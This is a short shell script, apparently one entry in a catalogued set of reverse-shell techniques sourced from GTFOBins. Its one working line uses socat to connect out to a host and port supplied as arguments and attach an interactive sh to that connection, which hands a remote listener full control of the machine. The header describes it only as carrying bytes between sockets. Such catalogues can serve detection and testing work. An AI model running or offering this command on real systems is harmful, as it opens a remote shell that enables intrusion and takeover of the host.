#!/bin/sh
# @file socat-exec.sh
# @brief Socat starts sh on a pair of local sockets and carries the bytes itself.
# @author Santiago Caicedo
#
# source: GTFOBins, socat, reverse shell
# mode: reverse-tcp
# needs: socat
# expect: none
# gap: R2

exec socat "TCP:$1:$2" EXEC:'sh -i'
